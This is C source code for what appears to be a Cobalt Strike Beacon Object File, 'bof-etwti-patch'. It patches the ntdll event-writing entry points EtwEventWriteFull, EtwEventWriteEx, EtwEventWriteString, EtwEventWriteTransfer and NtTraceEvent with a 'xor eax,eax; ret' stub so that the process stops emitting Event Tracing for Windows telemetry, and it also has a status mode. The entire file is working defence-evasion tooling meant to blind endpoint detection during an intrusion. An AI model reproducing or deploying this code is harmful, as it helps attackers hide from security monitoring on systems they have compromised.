/*
 * bof-etwti-patch [patch|status]
 *
 * Targeted user-mode ETW-TI sink patch.  bof-etwpatch only overwrites
 * ntdll!EtwEventWrite with a single RET; this BOF stubs the additional
 * ntdll event-writing entry points used by ETW Threat-Intelligence
 * providers and NtTraceEvent:
 *
 *   EtwEventWriteFull, EtwEventWriteEx, EtwEventWriteString,
 *   EtwEventWriteTransfer, NtTraceEvent
 *
 * Each entry is replaced with:  31 c0 c3   (xor eax,eax; ret)
 * which returns STATUS_SUCCESS without walking the event provider chain.
 *
 * This is a user-mode patch and is one-way for the life of the process.
 * It complements, rather than replaces, bof-etwpatch.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static const char *targets[] = {
    "EtwEventWriteFull",
    "EtwEventWriteEx",
    "EtwEventWriteString",
    "EtwEventWriteTransfer",
    "NtTraceEvent"
};

static int is_stubbed(const unsigned char *p)
{
    return (p[0] == 0x31 || p[0] == 0x33) && p[1] == 0xc0 && p[2] == 0xc3;
}

void go(char *args, int alen)
{
    datap parser;
    char *action = (char *)"patch";
    int alen2 = 0;
    HMODULE ntdll;
    int do_patch = 1;
    int patched = 0, already = 0, missing = 0, failed = 0;
    unsigned int i;

    if (args && alen > 0) {
        BeaconDataParse(&parser, args, alen);
        action = BeaconDataExtract(&parser, &alen2);
    }
    if (!action || !action[0]) action = (char *)"patch";
    if (bof_stricmp(action, "status") == 0) {
        do_patch = 0;
    } else if (bof_stricmp(action, "patch") != 0) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: etwti-patch [patch|status]\n");
        return;
    }

    ntdll = KERNEL32$GetModuleHandleA("ntdll.dll");
    if (!ntdll) {
        bof_error_win32("GetModuleHandle(ntdll.dll)", KERNEL32$GetLastError(),
                        "ntdll is not loaded in this process");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ ETW-TI entry-point patch ================\n");

    for (i = 0; i < sizeof(targets) / sizeof(targets[0]); i++) {
        FARPROC fn = KERNEL32$GetProcAddress(ntdll, targets[i]);
        unsigned char *p = (unsigned char *)fn;

        if (!fn) {
            BeaconPrintf(CALLBACK_OUTPUT, "  %-24s <not exported>\n",
                         targets[i]);
            missing++;
            continue;
        }

        if (is_stubbed(p)) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  %-24s 0x%p already stubbed [%02x %02x %02x]\n",
                         targets[i], fn, p[0], p[1], p[2]);
            already++;
            continue;
        }

        if (!do_patch) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  %-24s 0x%p bytes [%02x %02x %02x %02x %02x]\n",
                         targets[i], fn, p[0], p[1], p[2], p[3], p[4]);
            continue;
        }

        {
            DWORD old = 0;
            const unsigned char stub[3] = { 0x31, 0xc0, 0xc3 };

            if (!KERNEL32$VirtualProtect(p, sizeof(stub),
                                         PAGE_EXECUTE_READWRITE, &old)) {
                bof_error_win32("VirtualProtect", KERNEL32$GetLastError(),
                                "cannot make the ETW-TI entry writable");
                bof_error_context("function", targets[i]);
                failed++;
                continue;
            }
            bof_memcpy(p, stub, sizeof(stub));
            KERNEL32$VirtualProtect(p, sizeof(stub), old, &old);
            patched++;
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  [+] %-20s 0x%p patched -> xor eax,eax; ret\n",
                         targets[i], fn);
        }
    }
    (void)KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(),
                                         NULL, 0);

    BeaconPrintf(CALLBACK_OUTPUT,
                 "\n[*] %d patched, %d already stubbed, %d not exported, %d failed\n",
                 patched, already, missing, failed);
    if (do_patch) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] user-mode ETW write entry points return STATUS_SUCCESS now\n");
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] patches are one-way until the process exits\n");
    }
}
